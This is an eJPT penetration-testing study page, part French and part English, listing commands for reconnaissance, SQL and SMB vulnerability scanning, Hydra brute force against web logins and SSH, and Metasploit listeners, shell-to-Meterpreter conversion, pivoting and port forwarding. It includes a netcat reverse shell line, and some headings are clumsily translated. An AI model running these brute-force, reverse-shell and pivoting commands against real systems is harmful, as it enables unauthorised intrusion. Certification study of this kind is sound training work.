---
description: >-
  eJPT certification preparation notes, practical methodology, commands, and
  resources for junior penetration testing workflows.
icon: globe
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# Guide pratique de certification eJPT

{% hint style="danger" %}
The **eJPT (eLearnSecurity Junior Penetration Tester)** is a certification for entry into pentesting proposed by eLearnSecurity. It validates fundamental penetration testing skills, including vulnerability recognition, exploitation, and post-exploitation. The exam is **practical** and consists of compromising a simulated environment, making it ideal for beginners wanting to demonstrate their offensive cybersecurity skills.
{% endhint %}

{% embed url="https://security.ine.com/certifications/ejpt-certification/" %}

## Reconnaissance

### **Network Scan**

Scanning equipment on a network:

```bash
nmap -sn 10.10.10.10/24
arp-scan -l
masscan 10.10.10.10/24 -p1-65535 --rate=10000
```

Scanning open ports on specific equipment:

{% code overflow="wrap" %}
```bash
nmap --open -sS --min-rate 2000 -p- -n -Pn -vvv 10.10.10.10
rustscan -a 10.10.10.10 --ulimit 5000
```
{% endcode %}

Scanning open ports on several devices:

{% code overflow="wrap" %}
```bash
nmap --open -sS --min-rate 2000 -p- -n -Pn -vvv 10.10.10.10,20,30,36 -oG allPorts
```
{% endcode %}

Extraction des ports ouverts :

{% code overflow="wrap" %}
```bash
grep '[0-9]' allPorts | cut -d '/' -f1 | sort -u | xargs | tr ' '  ','
```
{% endcode %}

* Exemple de sortie : `22,80,135,445,9543,2214`

Detailed scan of the versions of the detected services:

```bash
nmap --open -sCV -p 22,80,135,445,9543,2214 10.10.10.10,20,30,36 -oN targeted
```

**Ping Sweep on a Linux network**

```bash
for i in {1..254} ;do (ping -c 1 192.168.1.$i | grep "bytes from" &) ;done
```

### **Vulnerability Analysis**

Web vulnerability scanning with Nikto:

```bash
nikto -url http://website.com
```

Detecting SQL vulnerabilities with SQLmap:

```bash
sqlmap -r request --dbs
```

Scanning for SMB vulnerabilities:

```bash
nmap -p445 --script"smb-vuln-*" 10.10.10.10
enum4linux -a 10.10.10.10
crackmapexec smb 10.10.10.10 --shares
```

## Exploitation

#### **Brute force attack with Hydra**

**Login panel:**

{% code overflow="wrap" %}
```bash
hydra -l admin -P /usr/share/wordlists/rockyou.txt 10.10.10.10 http-post-form "/admin/admin.php:username=^USER^&password=^PASS^:Incorrect" -t 64 -F
```
{% endcode %}

**Brute-force SSH with Hydra:**

```bash
hydra -l root -P /usr/share/wordlists/rockyou.txt ssh://10.10.10.10
```

## Metasploit – Pivoting and post-mining

### Metasploit reverse shell

**Using Metasploit to gain access**

```bash
msfconsole
```

Configuration d'un listener :

```bash
use multi/handler
set LHOST 10.10.10.10
set LPORT 443
run
```

Sending a reverse shell with Netcat:

```bash
nc 10.10.10.10 443 -e /bin/bash
```

Background of the session:

```bash
sessions
```

### Metasploit to Meterpreter

**Method 1 - Converting a Shell to Meterpreter**

Chargement du module de conversion :

```bash
use shell_to_meterpreter
```

Configuration de la session et du port :

```bash
set LHOST 10.10.10.10
set lport 443
set session 1
```

Interaction with the Meterpreter session:

```bash
sessions -i 2
```

Adding a route to access another network segment:

```bash
route add 192.168.100.0/24 2
```

**Method 2 - Using Highway**

* Chargement du module `autoroute` :

```bash
use multi/manage/autoroute
```

Configuration of the session and execution:

```bash
set session 2
run
```

**Network scan from Metasploit**

* Scanning the ports of a rotated machine:

```bash
use auxiliary/scanner/portscan/tcp
set RHOSTS 192.168.100.21
run
```

### **Metasploit redirection de port**

* Added a forward port to access a remote service:

```bash
sessions -i 2
portfwd add -l 8080 -p 80 -r 192.168.100.21
```

List of redirection rules:

```bash
portfwd
```
